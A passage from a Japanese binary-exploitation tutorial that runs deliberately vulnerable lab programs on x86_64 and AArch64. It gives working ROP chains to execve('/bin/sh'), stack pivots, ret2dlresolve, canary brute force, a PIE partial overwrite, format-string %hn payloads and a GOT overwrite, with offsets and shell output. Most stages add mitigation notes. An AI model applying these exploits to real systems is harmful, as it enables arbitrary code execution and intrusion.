`objdump` でフレームを読むと `main` は `sub rsp, 0x110`、`buf` は `rbp-0x110`。`buf` → 保存 RIP は 272（保存 rbp）+ 8 = **280**。`read(0, buf, 512)` なので 512 バイトまで入ります。

```text
280 = buf[256] + 保存 rbp[8] の後ろ
chain: pop rdi | "/bin/sh" | pop rsi | argv | pop rdx | 0 | pop rax | 59 | syscall
```

`gadgets.S` に `/bin/sh` と argv 配列を `.data` に置いてある（`-no-pie` なので絶対アドレスで埋め込まれる）。

```console
$ ./exploit_x64.py --level Lv20
main=0x4017c5 binsh=0x4b00d0 argv=0x4b00f8 syscall=0x401834 payload=352B
uid=1001(takano32) gid=1001(takano32) groups=...
STATIC_X64_OK
STATIC_SYSCALL_LV20
```

実測 10 回で **10/10**。

ここで引っかかったのが2つ。

- **`checksec` はこのバイナリを `canary: yes` と報告する。** libc.a 側の関数が `__stack_chk_fail` を参照しているためで、`-fno-stack-protector` でビルドした `main` のフレームにはカナリアが無い（`objdump` の prologue に `fs:0x28` が無いことで確認）。checksec の 1 行を「main にカナリアがある」と読むと、この段階を誤って「無理」と判断してしまう
- **コマンドはシェルに `-c` で渡す。** 入力が `read(2)` のループなので、ペイロードを送ったあとは EOF にする必要があり、そうすると対話シェルの stdin も閉じている。`execve("/bin/sh", ["/bin/sh", "-c", "id; echo …"], NULL)` にして、シェル自身に1回で仕事をさせる。判定もシェルの出力（`uid=`）で見る — `write(1, buf, n)` がペイロードをそのまま返すので、echo を見ると偽陽性になる

**防御側の対策**: 静的リンクにしてもバイナリ内の既存ガジェットと syscall で任意実行できるため、根本的には `read` の長さ検証（境界検査）に加え、`-fPIE -static-pie` ＋ `-fstack-protector-strong` で固定アドレスと戻り先書換えを同時に封じる必要があります。

### レベル 10: 保存 rbp を壊して `leave; ret` でピボット（aarch64 の Lv16 と対）

題材は [`hello_pivot.c`](./hello_pivot.c)。`vuln()` は `buf[64]` に **72 バイトしか読まない**ので、保存 RIP（buf+72）には届かず、届くのは buf+64 の**保存 rbp だけ**です。「戻り先は書けない」状況で、rbp を経由して制御を取ります。

```text
vuln の leave   : rbp ← stage（偽の値）。rsp は vuln のフレームのまま
middle の leave : rsp ← rbp(= stage)。pop rbp で stage[0:8]、ret で stage[8:16]
以降は .bss の stage 上の ROP チェーン
```

1回目は `main` の `read(0, stage, 512)` が受けて .bss に2段目を置き、2回目は `vuln` の `read(0, buf, 72)`。

```console
$ ./exploit_x64.py --level Lv16
stage=0x4040b0 vuln=0x401136 middle=0x401167 syscall=0x4011d3
uid=1001(takano32) gid=1001(takano32) groups=...
PIVOT_X64_OK
PIVOT_LV16
```

実測 10 回で **10/10**。

**ここで1回空振りした。** `middle()` にローカル変数が無いと、gcc は epilogue を `pop rbp ; ret` にしてしまい（rsp が rbp と等しいままなので `leave` が要らない）、ピボットが起きません。実測ではピボットせず exit 0 で静かに終わり、「チェーンが間違っている」ように見えました。`middle()` に `char pad[32]` を置いて `leave; ret` を出させたら通りました（`objdump` で確認）。aarch64 では `alloca` で `mov sp, x29` を出させたのと同じ話で、**ピボット元の命令を逆アセンブルで確かめる**のが先です。

**防御側の対策**: 入力長制御（`buf` 境界内のみ読む）・スタックカナリア・PIE によるコード／`.bss` アドレスのランダム化、および Shadow Stack / PAC などの制御フロー整合性（CFI）によりピボット先の偽フレーム実行を止められます。

### レベル 11: ret2dlresolve で libc を漏らさず `system` を呼ぶ（aarch64 の Lv21 と対）

この段階の主張は「**libc のアドレスを1つも知らないまま `system` を呼べる**」。題材は [`hello_dl.c`](./hello_dl.c)（No PIE / Partial RELRO / NX）。仕掛けは、動的リンカ自身に解決させることです（手法の原典: **Nergal, "The advanced return-into-lib(c) exploits: PaX case study", Phrack 58 §5, 2001-12-28**）。

1. 1回目の `read(0, stage, 1024)` で、偽の `Elf64_Sym` / `Elf64_Rela` / シンボル名 `system` を `.bss` の `stage` に置く
2. 2回目の `read(0, buf, 512)` で戻り先を **PLT0** に差し替える。PLT0 は `push [got+8]`（link_map）→ `jmp [got+16]`（`_dl_runtime_resolve`）なので、スタックに置いたリロケーション番号から偽の Rela を引き、`system` を解決して呼ぶ
3. コマンド文字列は `system` の第1引数として RDI に置く（`gadgets.S` の `pop rdi; ret`）

```console
$ ./exploit_x64.py --level Lv21
stage=0x4040b0 plt0=0x401020 chain=32B payload=296B dl_payload=98B
uid=1001(takano32) gid=1001(takano32) groups=...
DLRESOLVE_X64_OK

qemu: uncaught target signal 11 (Segmentation fault) - core dumped
DLRESOLVE_LV21
```

実測 10 回で **10/10**。`system` から戻る先が無いので最後は SIGSEGV で落ちますが、判定は `system` が走った証拠（`uid=` と DLRESOLVE_X64_OK）で行います。

前提が3つあって、**IBT を切らないと成立しません**。Ubuntu の gcc は既定で `-fcf-protection` を渡すため、そのままだと `.plt.sec` ができて PLT0 が「`endbr64` 込みの別物」になり、ret2dlresolve が前提にする `push [got+8] ; jmp [got+16]` の形になりません。`-fcf-protection=none` を明示して、`objdump` で PLT0 の2命令を確認してから撃ちます（ついでに pwntools の `ROP` は `pop rdi; ret` を要求するので、`hello_dl` にも `gadgets.S` をリンクしています）。

### レベル 12: fork サーバで canary を1バイトずつ総当たり（aarch64 の Lv13 と対）

題材は [`hello_fork.c`](./hello_fork.c)。既定の防御（canary / PIE / NX / Full RELRO）のままで、1レコード読むたびに `fork` して子で `memcpy` します。**カナリアは fork でコピーされるので子ごとに同じ値**。だから「間違えば `SIGABRT` / 当たれば正常終了」という1ビットだけで、1バイトずつ確定できます（LSB は `0x00` 既知なので 7 バイト）。

- 入力は「長さ 2 バイト（LE） + 本体」のバイナリ形式。テキスト行だと NUL で切れてカナリアを書けない
- 子の `child ok` は **canary 検査より前**に出るので判定に使えない。使うのは親が出す `child exit 0` / `child signal 6`
- 最後に「回収した値で通る」と「わざと間違えると `SIGABRT`」の両方を確かめる（対照実験）

```console
$ ./exploit_x64.py --level Lv13
canary=00995183a74a8e01 試行=[154, 82, 132, 168, 75, 143, 2] 合計=756 fork=756
回収した値で通す=True / わざと間違えると SIGABRT=True fork=758
FORK_CANARY_LV13
```

実測 10 回で **10/10**、fork 数は 563〜1169（平均 900 ほど）、1 回 8 秒前後。

**ここで1つ外した。** `char buf[64]` だから canary は +64 だと思って総当たりを書いたら、全バイトが「1回目で当たる」になり `canary=0000000000000000` と出ました。この x64 ビルドでは gcc が `sub rsp, 0x60` として `buf` を `rbp-0x50` に置き、canary は `rbp-0x8`。**あいだに 8 バイトの詰め物が入るので、buf から canary まで 72 バイト**でした（`objdump` で確認、73 バイトで `stack smashing detected`）。ソースの配列長はオフセットではない。

### レベル 13: PIE の下位2バイトだけ書き換える（aarch64 の Lv18 と対）

題材は [`hello_pie.c`](./hello_pie.c)（既定の PIE + NX、canary なし、**fork サーバ**）。`vuln()` の `buf[64]` は `rbp-0x40` なので保存 RIP は **buf+72**。ここを**2 バイトだけ**書き換えます。

```python
payload = b"A" * 72 + p16((候補 + win) & 0xffff)
```

- 2 バイトしか書かないので、**上位ビットは元の戻り先から引き継がれる**。元の戻り先も `win` も同じ 64KB 領域にあるので、PIE のベースを知らなくても着地する（リーク不要）
- ただしベースは 4KB 境界までしか揃わないことがあり、その場合は bits12-15 の 4 ビットが不明 → **16 通り**
- しかもベースはプロセスごとに変わる。実測（ubuntu-26.04 ネイティブ）では **20 回で 11 通り**。起動し直しながら総当たりすると候補が毎回ずれるので、題材を fork サーバにしてある。子は親のベースを引き継ぐので、**同じベースのまま** 16 通りを順に試せる（外れた子は SIGSEGV で死ぬだけ）

```console
$ ./exploit_x64.py --level Lv18
win のオフセット = 0x1249（下位 16 ビット = 0x1249）
ベースの下位 16 ビット: ['0x6000']（1 通り）
→ ベースはプロセスごとに変わるので、fork サーバで同じベースのまま候補を試す
  0x0000: child signal 11
  ...
  0x6000: child exit 0
ベース下位 16 ビット = 0x6000 で当たり（fork でベースが固定）
PIE_PARTIAL_LV18
```

実測 10 回で **10/10**。

**qemu とネイティブで意味が変わる段階。** qemu ではゲストの PIE が固定なので候補 1 つで当たり、ネイティブではベースが動くので 16 通りを試すことになる（測定値は[付録D.5](#d5-qemu-越しの検証をどこまで信用するか)）。同じ段階が、環境によって「1 通り」と「16 通り」の両方の顔を見せる。

### レベル 14: FORTIFY_SOURCE が止めるもの（aarch64 の Lv22 と対）

題材は `hello_fmt_fortify`（`hello_fmt` と同じソースを `-O1 -D_FORTIFY_SOURCE=2` でビルド）。**FORTIFY は -O1 以上でしか効かない**（`-O0` では `printf` が `_chk` 系に置き換わらない）ので、この題材だけ `-O1` にしてある。それ以外の緩和策（full RELRO / canary / NX / PIE）はレベル5と同じ。つまりこの対照の違いは FORTIFY だけ。

```console
$ /usr/bin/python3 exploit_x64.py --level=Lv22
1) 素の %p 連打: rc=0 canary=b'0x…00' → 通る      ← canary まで取れる
FORTIFY_LEAK_PLAIN_OK
2) 位置指定 %39$p: rc=-6 → 止まった                ← *** invalid %N$ use detected ***
FORTIFY_NDOLLAR_BLOCKED
3) %hn の書き込み: rc=-6 → 止まった                 ← *** %n in writable segments detected ***
FORTIFY_WRITE_BLOCKED_X64
```

- **止まるもの**: `%n`（書き込み）と**位置指定 `%N$` そのもの**
- **`%n` が止まるのは「書式文字列が書き込み可能なメモリにあるとき」だけ**。glibc の `__printf_chk` はその条件で `*** %n in writable segments detected ***` / `*** invalid %N$ use detected ***` を出して abort する。本教材の題材は `printf(buf)` で **`buf` がスタック上（書き込み可）**なので止まるが、書式が `.rodata` のリテラルなら `%n` は**そのまま通る**（この箱で実測: `printf("A%n", &x)` は `x=1`・rc=0 で abort しない。スタックの書式に差し替えると abort）
- **FORTIFY は溢れそのものは止めない**。Lv22 の題材は canary も有効なので、「止めたのが FORTIFY か canary か」は切り分けが要る（Lv22 が見ているのは書き込みの abort で、溢れの停止ではない）
- **止まらないもの**: 素の `%p` 連打（位置指定なし）。canary も libc の値も取れる
- つまり **FORTIFY があると「レベル7（GOT 書き換え）」は不可能になる**（書き込み口が消える）が、「レベル5（リーク）」は素の `%p` 連打で成立する。位置指定が使えないぶんだけペイロードが長くなる
- 素の `%p` 連打では **38 番目**が canary。Lv5 のスクリプトが使う **`%39$p` と 1 つずれるが、これは数え方の違いではない** —— **glibc の位置指定は書式自身を数に入れず、`%N$p` は N 番目の `%p` と一致する**（同一プロセスで実測: `%39$p` == 39 番目の `%p`）。ずれるのは**ビルド差**で、FORTIFY 版は `-O1` なのでフレームが 1 スロット動く（実測: `-O0` の `hello_fmt` は 39 番目、`-O1` の `hello_fmt_fortify` は 38 番目）

### レベル 15: 書式文字列の「書き込み」でアプリのデータを書き換える（aarch64 の Lv12 と対）

題材 `hello_fmt_write`（`g_flag` が `"NO"`、`strcmp(g_flag, "YES") == 0` なら `gadget_exec_cmd()`）。
Full RELRO / Canary / NX / PIE のフル装備で、**GOT は書き換えられません**（レベル7の手が使えない）。
そこで狙うのはアプリ自身のデータ `g_flag` です（CWE-134 による Write-what-where＝[CWE-123](https://cwe.mitre.org/data/definitions/123.html)）。

```text
%45$p  → PIE + main（0x1279）→ g_flag = base + 0x4010
g_flag の下位 2 バイト = 0x4559 ("YE")、+2 = 0x0053 ("S\0")
payload = b"%83c%15$hn" + b"%17670c%14$hn" + 埋め + p64(g_flag) + p64(g_flag+2)
```

- `%hn` は「その時点までの出力バイト数」を 2 バイトで書くので、**小さい値（83）を先**、大きい値（17753）を後に置きます。逆にすると巻き戻せません
- ポインタは `buf+64`（6 番目の引数が `buf+0` なので 14 番と 15 番）。`scanf("%s")` は **NUL を普通のバイトとして書く**ので、アドレスに 0x00 が入っていても切れません（切れるのは空白バイトだけ）
- aarch64 の Lv12 は戻り先（フレーム）を壊しますが、こちらはフレームのアドレスを漏らさずに済みます

**実測**: 3 回とも 80 バイトのペイロードで `PWNED_X64_LV12`。出力は約 17.8 KB（`%c` の埋め草）。

```console
$ ./exploit_x64.py --level Lv12
```

### レベル 16: 引数を積んでから libc の関数を呼ぶ ROP チェーン（aarch64 の Lv11 と対）

「ret2libc で `system` を呼ぶ」だけなら引数は 1 個ですが、チェーンで複数を積む形も見ておきます。

```text
pop rdi → gadget_msg_lv11 → puts@plt → main
```

`puts(msg)` が `PWNED_X64_LV11` を出したあと `main` に戻って、そのまま正常終了します。
**実測**: `gadget_pop_rdi=0x401180`、`gadget_msg_lv11` は `gadgets.S` に置いた文字列、
`puts@plt` と `main` は No PIE なので固定。qemu 越しに 3/3 で通りました。
（**防御側の対策**: この題材には canary / PIE が無いため `.text` のガジェットだけで連鎖が成立します。`-fPIE -pie` と `-fstack-protector-strong` で固定アドレス依存と戻り先書換えを同時に止められます）。

```console
$ ./exploit_x64.py --level Lv11
```


### レベル 17: 範囲検査の無い添字で未解決 GOT を書き換える（aarch64 の Lv23 と対）

ここまでの 16 段階は「緩和策をどう剥がすか」の話でした。最後のこの段階は向きが逆で、
**緩和策を全部積んだまま**（Canary・NX・PIE・ASLR 有効）で攻略します。穴は題材のこの 1 行です。

```c
char grid[64];       /* .bss。この表の bounds は誰も見ていない */
...
grid[i] = (char)v;   /* i は long。負でも巨大でも通る（CWE-129） */
```

`i` は相対オフセットなので **PIE のベースで打ち消し合い、リークは要りません**。
`-z lazy`（部分 RELRO）なので `fflush` の GOT はまだ自分の遅延スタブを指したまま。そこを
`win()` に向け替えると、main の最後の `fflush(stdout)` で `win` が走ります。

```console
$ ./exploit_x64.py --level Lv23
[*] base=0x555555556000 win=0x5555555571e9 fflush@got(未解決)=0x555555557070 grid=0x4060
[*] 書き換えたのは下位 2 バイト（上位 6 バイトはベースのまま）: byte0=0xe9@grid[-64], byte1=0x71@grid[-63]
index? value? stored -64 233
index? value? stored -63 113
index? PWNED_IDX_X64_LV23
[*] exit status = 0
```

- **canary は無関係**（リターンアドレスを触っていない）。**NX も無関係**（コードを置いていない）。
  **PIE も無関係**（インデックスは相対）。止まるのは **RELRO=full** のときだけ（GOT が読み取り専用）
- x86_64 はページが 4KB なので、ベースのビット 12-15 が実行のたびに変わります。実測では
  リンク時の下位バイトをそのまま書くと `0x5555555511e9` に飛んで SIGSEGV しました。そこで
  この段階は検証ハーネスから `/proc/<pid>/maps` でベースを読み、未解決 GOT の実際の値も
  `/proc/<pid>/mem` で見てから、違うバイトだけを書きます（libc のベースを maps から取るのと
  同じ便宜的な措置で、本来は書式文字列などでリークしてから書く = レベル 5 / 15 の手順）
- aarch64 はページが 64KB なのでベースの下位 16 ビットが常に 0 で、リンク時の下位バイトが
  そのまま使えます（実測で 5/5 同じ 2 バイト）。詳しい実測は [5.30](#530-lv23-範囲検査の無い添字cwe-129) に
- **現実の悪用との接続（T317）**: 本教材では `scanf("%s")` に伴う空白文字（`0x09`–`0x0d`, `0x20`）の回避を扱いますが、現実のプロトコルや設定パーサでも区切り文字・NUL 終端・改行などの入力制約は同じ形で現れます。メモリ破壊やリークが実際に起きると、(1) 不正終了による**サービス拒否（DoS）**、(2) `%p`/`%s` や非 NUL 終端 `read` による**機密データ・メモリ配置の漏えい（CWE-125）**、(3) リターンアドレスや GOT の書き換え（CWE-123）による**権限昇格・任意コード実行**（ネットワーク越しならリモートコード実行: 例 Code Red CVE-2001-0500 / wu-ftpd CVE-2000-0573）へ直結します

### 番外編：その他のパターン

| パターン | 違い | 結果 |
| --- | --- | --- |
| [`hello_win.c`](./hello_win.c) | `system("/bin/sh")` を呼ぶバックドア `win()` を追加（カナリア/PIE 無効でビルド） | **ret2win**：リターンアドレスを `win` に向けるだけ。`levels_x64/lv07_ret2win.py` で対話シェル |
| [`hello_safe.c`](./hello_safe.c) | `scanf("%s")` → `scanf("%255s")`（正しい修正） | 300/4096 バイトでも **1 回の読み取りは 255 文字**で切り詰め（出力は複数行に割れる）、exit 0（`levels_x64/lv08_safe.py`） |
| [`hello_global.c`](./hello_global.c) | `buf` をグローバル(.bss)に移動 | `buf` が**スタックフレームの外**（.bss）にあるのでカナリアが付かない —— カナリアは「フレームの戻り先」を守る仕組みなので、そもそも対象外（「配列にだけ付く」という理解は誤り。下の 5.15 に実測表）。300/4096/5000 バイトは **exit 0 で落ちない**。20000 バイトで隣を壊して `malloc(): corrupted top size` で abort（`levels_x64/lv09_global.py`） |
| `gets(buf)` | 危険関数 `gets` を使いたい | **GCC 15 / C23 がコンパイル拒否**（言語側で根絶済み） |

```console
$ ./exploit_x64.py --level Lv7
[+] ... PWNED_RET2WIN / uid=... / SHELL_VIA_RET2WIN / win() 到達 & シェル: True

$ python3 -c 'print("A"*5000)' | ./x64/hello_safe     # → 正常終了（1 回の読み取りは 255 文字）
$ python3 -c 'print("A"*5000)' | ./x64/hello_global    # → 正常終了（落ちない＝溢れていない、ではない）
$ python3 -c 'print("A"*20000)' | ./x64/hello_global   # → malloc(): corrupted top size で abort（実測）
# x86_64 以外のホストでは `qemu-x86_64 -L /usr/x86_64-linux-gnu` を頭に付ける
# （`-L` を忘れると `Could not open '/lib64/ld-linux-x86-64.so.2'` で rc=255。実測）
```

> ℹ️ **補足**：ret2win は「PIE/カナリア無効」が前提。デフォルトの PIE 有効なら `win` のアドレスも毎回変わるので、結局リークが要ります。

---

## 5. AArch64（ARM64）版を攻略する

> ⚠️ **この章のアドレスはビルド依存**: 下に出てくる `0x400xxx` / PIE オフセットは、この箱で `make aarch64` したバイナリの実測値である。gcc やリンカ、ソースの追加で動くため、自分の環境で確かめるときは `nm hello_aarch64 | grep gadget_`、PIE 側は `readelf -s hello_aarch64_pie | grep gadget_` で引き直すこと。
>
> 🎯 **この章の前提・到達目標**: 前提は `§0`〜`§4` と `make aarch64` の実行環境。到達目標は ① x86_64 との ABI 差（`x30` 経由の `ret`、SP 16 バイト整列、prologue の `stp x29, x30` 配置）を説明できる、② `Lv1`〜`Lv23` を環境や緩和策と結び付けて読める。
>
> 🗺️ **節番号（`5.x`）と段階 ID（`LvN`）の索引**: `5.x` は本章の見出し順、`LvN` は `--level` の引数であり両者は別番号（例: `5.19 = Lv14`、`5.24 = Lv19`。一覧は [5.27](#527-段階の対応表aarch64)）。
> - **基礎・対照（Lv1〜Lv4, Lv7〜Lv9）**: [Lv1](#51-main-単体では取れない)（[5.1](#51-main-単体では取れない)〜[5.4](#54-scanfs-は空白で切る実測で踏んだ罠)） / [Lv2](#513-lv2-の対照実験-固定アドレスを殺しているのは-pieaslr-ではない) / [Lv3](#511-lv3-の対照実験-nx-が止めるのはスタック上のコード) / [Lv4](#56-lv4-既定防御フルでは届かないカナリアで-abort) / [Lv7](#510-lv7-ret2winwin-を戻り先にするだけ) / [Lv8](#514-lv8-溢れないを長さで示す) / [Lv9](#515-lv9-グローバル変数に置くとカナリアは付かないが戻り先にも届かない)
> - **書式・`read` リーク系（Lv5, Lv6, Lv10, Lv12, Lv15, Lv19, Lv22）**: [Lv5](#57-lv5書式文字列は-x86_64-と同じ流れで通る) / [Lv6](#59-lv6read0-buf-512-canary-を漏らして戻しx30-から-pie-を漏らして陥落) / [Lv10](#512-lv10-libc-を漏らして-ret2libc) / [Lv12](#517-lv12-書式文字列の書き込みhn) / [Lv15](#520-lv15-got-書き換え部分-relro) / [Lv19](#524-lv19-s-で任意の場所を読む) / [Lv22](#529-lv22-fortify_source-が止めるもの)
> - **ROP・総当たり・応用（Lv11, Lv13, Lv14, Lv16〜Lv18, Lv20, Lv21, Lv23）**: [Lv11](#516-lv11-rop-チェーン) / [Lv13](#518-lv13-fork-サーバの-canary-総当たり) / [Lv14](#519-lv14-sroprt_sigreturn) / [Lv16](#521-lv16-フレームポインタ経由のスタックピボット) / [Lv17](#522-lv17-mprotect-で-nx-を実行時に外す) / [Lv18](#523-lv18-pie-の下位-2-バイトだけ書き換える) / [Lv20](#525-lv20-静的リンクlibc-無しで-syscall-を直に組む) / [Lv21](#526-lv21-ret2dlresolvelibc-を漏らさず-system-を解決させる) / [Lv23](#530-lv23-範囲検査の無い添字cwe-129)

ARM のサーバ・Apple Silicon・スマホは AArch64 なので、同じ題材を ARM で動かすと**攻撃の形が変わる**。ここは付録ではなく本文として扱う。x86_64 と同じ並びで Lv1〜Lv6 と番外を揃え、そのうえで ARM だけの拡張（Lv10〜Lv21）と FORTIFY の段階（Lv22）・整数インデックス（Lv23）を足してある。段階の対応は 5.27 の表を見てほしい。実測環境は Ubuntu 26.04 / gcc 15.2 / aarch64。

```console
$ make aarch64                      # hello_aarch64 をビルド（x86_64 ホストではクロス compiler ＋ qemu-aarch64。付録D.2参照）
$ /usr/bin/python3 exploit_aarch64.py --level Lv1
uid=1001(takano32) ...
aarch64
PWNED_AARCH64_LV1
```

### 5.1. `main` 単体では取れない

AArch64 の gcc は各関数（`main` や `vuln`）のフレーム先頭 `[sp]`, `[sp+8]` に保存 x29/x30 を置き、`buf` を `sp+0x10` から上に取る（`hello_aarch64` の `vuln` では `stp x29, x30, [sp, #-272]!`、[`hello.c`](./hello.c) 単体の `main` でも同じ向き）。上方向に溢れる `scanf` では、まず**呼び出し元**の保存ペアに届く。`main` の呼び出し元は libc の `__libc_start_call_main` で、そこは戻らず `exit()` するため、x30 を潰しても PC は取れない。

実測: `hello_vuln` に 300 / 600 / 5000 バイトを食わせても正常終了し、**20000 バイトで初めて SIGSEGV**。

### 5.2. だから 1 段かます

`main` から `vuln()` を呼ぶ形（[`hello_aarch64.c`](./hello_aarch64.c)）にすると、`vuln` の溢れが `main` の保存 x30 を書き換え、`vuln → main` と戻った後の `ret` で PC を奪える。オフセットは **264**（`buf` 256 + `main` の保存 x29 8）で、数字は x86_64 と同じ。

### 5.3. `ret` は x30 を見る

x86 の `ret` はスタックから飛び先を pop するが、AArch64 の `ret` は **x30（LR）** へ分岐する。ROP を繋ぐには x30 を更新するガジェットが要る。教材では [`gadgets_aarch64.S`](./gadgets_aarch64.S) に `ldp x0, x30, [sp], #16 ; ret` を置き、1 個で「引数 + 飛び先」を同時に設定できるようにした。

### 5.4. `scanf("%s")` は空白で切る（実測で踏んだ罠）

libc の `system` は `base + offset` で `0x40000009bf90` のようになり、**3 バイト目が `0x09`（タブ）**。`scanf("%s")` はここで入力を切るので、アドレスの上位が 0 で埋められて `0xbf90` に飛んで SIGSEGV する。x86 の exploit でも `0x0a` を避けるのは定番だが、AArch64 の libc アドレスは `0x09` を踏みやすい。

回避策としてこの教材では libc を使わず、バイナリ内の固定アドレス `gadget_exec_cmd`（`execve("/bin/sh", {"/bin/sh","-c",cmd}, NULL)`）へ飛ばしている。ペイロードに埋めるアドレスは、空白バイトを含まないものを選ぶこと。

### 5.5. 緩和策は同じように効く

`make aarch64` は Canary / NX / PIE を外した版。デフォルト防御のままでは x86_64 版と同じくリーク口が無いと詰まる。PAC（ARMv8.3）や BTI が有効な環境では、さらに別の壁が増える。

### 5.6. Lv4: 既定防御フルでは届かない（カナリアで abort）

`hello_aarch64_prot` は [`hello_aarch64.c`](./hello_aarch64.c) を**既定の緩和策のまま**ビルドしたもの。`checksec` の実測は Full RELRO / Canary / NX / PIE。Lv1 と同じペイロード（264 バイト + 固定ガジェット）を送っても、`vuln` から戻るときにカナリアの検査で止まる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 4
[*] exit status = -6
*** stack smashing detected ***: terminated
[*] Lv4: 乗っ取り不可（カナリアで abort）
NO_PWN_ALL_MITIGATIONS_AARCH64
RESULT: Lv4 PASS
```

この段階の「成功」は**落とせないこと**。台帳の marker は `NO_PWN_ALL_MITIGATIONS_AARCH64` で、`verify.sh` はその文字列が出力に出たかで判定するので、攻撃が通らない段階でも成功時に 1 行出す（判定を終了コード任せにすると、失敗を検出しない段階が PASS し得る）。ここを崩すにはリーク口が要る、というのが 5.7 以降の話。

### 5.7. Lv5（書式文字列）は x86_64 と同じ流れで通る

`printf(buf)` 版（[`hello_aarch64_fmt.c`](./hello_aarch64_fmt.c)、デフォルト防御フルのまま）は、位置指定で必要な 2 個だけ取れる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 5
[+] canary=0x321f9b48bb3b9500 pie=0xc4eeb1500000 win=0xc4eeb1501084 (attempt 1)
uid=1001(takano32) ...
PWNED_AARCH64_LV5
```

- カナリアは `%41$p`（`buf+256`）、戻り先は `%43$p`（`buf+272` = `main+0xc`）。`%42$p` は x29
- 連番 `%p` を 60 個並べる必要はない。ペイロードは `%41$p.%43$p` の 11 バイトで済む（実測 10/10 成功）
- そこから PIE ベースを引いて、`gadget_exec_cmd` に飛ばす
- カナリアもアドレスも `scanf("%s")` を通るので、空白バイトが混ざったら**プロセスごと引き直す**。リークと本番は同一プロセスで行う（カナリアも PIE もプロセス固有）

### 5.8. ガジェットのオフセットは 0x0a / 0x0b を避ける

PIE ベースはページ境界なので、オフセットの下位 2 バイトがそのままアドレスに出る。`0xa08` は 2 バイト目が `0x0a`、`0xb08` は `0x0b` で、どちらも空白文字。`gadgets_aarch64.S` では `.space 0x64c` を挟んで、非 PIE 版 `0xe14` / PIE 版 `0x1290` に置いてある。x86 で `0x0a` を避けるのと同じ話だが、ARM は `0x0b`（VT）も食らう（現実の入力パーサでも改行や空白の除外が同種のペイロード制約になる）。
また [`hello_aarch64_fmt.c`](./hello_aarch64_fmt.c) の `printf(buf)` は **CWE-134**（情報漏えい CWE-125 → 権限昇格/RCE、例: wu-ftpd CVE-2000-0573）の縮図で、実環境ではクラッシュ（DoS）だけでなく秘密値窃取と制御奪取の入口になる。

### 5.9. Lv6（`read(0, buf, 512)`）: canary を漏らして戻し、x30 から PIE を漏らして陥落

フレームは `buf = sp+8`、カナリア `sp+264`、保存 x29 `sp+272`、x30 `sp+280`。buf からのオフセットは 256 / 264 / 272。実測はこうなった（`hello_aarch64_read`、送った長さ → echo 長 → 漏れた量）。

| 送信 | echo | 漏れ | 観測 |
| ---: | ---: | ---: | --- |
| 10 | 11 | 0 | 隣のバイトが `0x00` で止まる |
| 256 | 257 | 0 | カナリアの LSB が `0x00` なので止まる |
| 257（LSB を `0x41` に） | 271 | **13** | カナリアの 7 バイト + x29 の先頭 6 バイト（`[stack]`） |
| 264 | 271 | 6 | x29 = スタックポインタ（`maps` の `[stack] rw-p` と一致） |
| 288 | 295 | 6 | x30 の先 = libc（`maps` の `libc.so.6 r-xp` と一致） |
| 512 | 513 | 0 | 次のバイトが `0x00` |

カナリアの LSB は `0x00` と分かっているので、257 バイト送って 7 バイト漏らせば**カナリア全 8 バイトを復元できる**。さらに 257 バイトを `0x00` 終端で送り直すとカナリアが元に戻り、その後の上書き（カナリアは正しい値）で **abort せずに正常終了する（5 回連続で exit 0 を確認）**。つまり「漏らして戻せる」ので、カナリアは越えられる。

ここで一度つまずいた。`puts` は buf の後ろを続けて読むが、**x29 の上位 2 バイトが `0x0000` なので必ず x29 の途中で止まり、x30（PIE の戻り先）には届かない**。x30 の下位 2 バイトを総当たりする案が 16 通り全滅したのはこれが理由だった。

解き方は「漏らすときだけ LSB を非ゼロにする」だった。順番はこうなる。

1. 257 バイト（LSB を `0x41`）で canary[1..7] を漏らす
2. 272 バイト送るとき、LSB は `0x41` のまま（非ゼロ）、canary[1..7] は本物、x29 は `B`×8 で埋める → `puts` が x29 を越えて **x30（`main+0xc` = PIE）まで届く**
3. 257 バイトを `0x00` 終端で送って canary の LSB を戻す（カナリアは正規化される）
4. canary を保ったまま x30 を `gadget_exec_cmd` に差し替える → `execve`

`read()` は空白文字の制約が無いので、`scanf("%s")` 版のようにアドレスの引き直しは要らない。実測は1回目で決まり、`py=0xc21479f70000` から `PWNED_AARCH64_LV6` が出て exit 0。Lv6 も x86_64 版と同じく「リークして乗っ取る」段階として成立する。

### 5.10. Lv7: ret2win（`win()` を戻り先にするだけ）

[`hello_aarch64_win.c`](./hello_aarch64_win.c) は `system("id; uname -m; echo PWNED_RET2WIN_AARCH64")` を呼んで `_exit(0)` する `win()` を持つ。カナリアと PIE を外してビルドしてあるので `win` のアドレスは固定（`checksec` の実測は Partial RELRO / Canary 無し / NX / No PIE）。やることは Lv1 と同じで、264 バイトのあとに `p64(win)` を置くだけ。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 7
[+] Starting local process './hello_aarch64_win': pid 2863350
uid=1001(takano32) ...
aarch64
PWNED_RET2WIN_AARCH64
```

`win` のアドレスに空白バイト（`0x09`〜`0x0d`, `0x20`）が入ると `scanf("%s")` がそこで切れるので、段階は `clean()` で検査してから送り、汚れていたら「ガジェットのアドレスに空白バイトが入っている」で失敗にする。`win` から戻る先は無いので、関数の中で `_exit(0)` して終わる。

PIE が有効なら `win` のアドレスも毎回変わるので、結局リークが要る（第4章の番外編と同じ話）。

### 5.11. Lv3 の対照実験: NX が止めるのは「スタック上のコード」

Lv3 は「NX 有効でも .text のガジェットなら通る」だけでは、NX が何を止めるのかが見えない。そこで同じペイロードをスタック上のコードに向けて撃ち、`-z execstack` 版と `_nx` 版を並べる。

`gadgets_aarch64.S` に `gadget_jmp_sp`（`mov x16, sp ; br x16`）を置いた。`main` の epilogue 直後の sp は `buf+272` なので、ペイロードの 272 バイト目からコードを置けばアドレスを一切知らなくても飛べる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 3
[*] gadget_jmp_sp = 0x400788  shellcode = 55 バイト
[*] execstack: exit=0 マーカー=あり
[*] nx: exit=-11 マーカー=なし
[*] Lv3 対照: execstack は実行できて、NX は SIGSEGV で止める
RESULT: Lv3 PASS
```

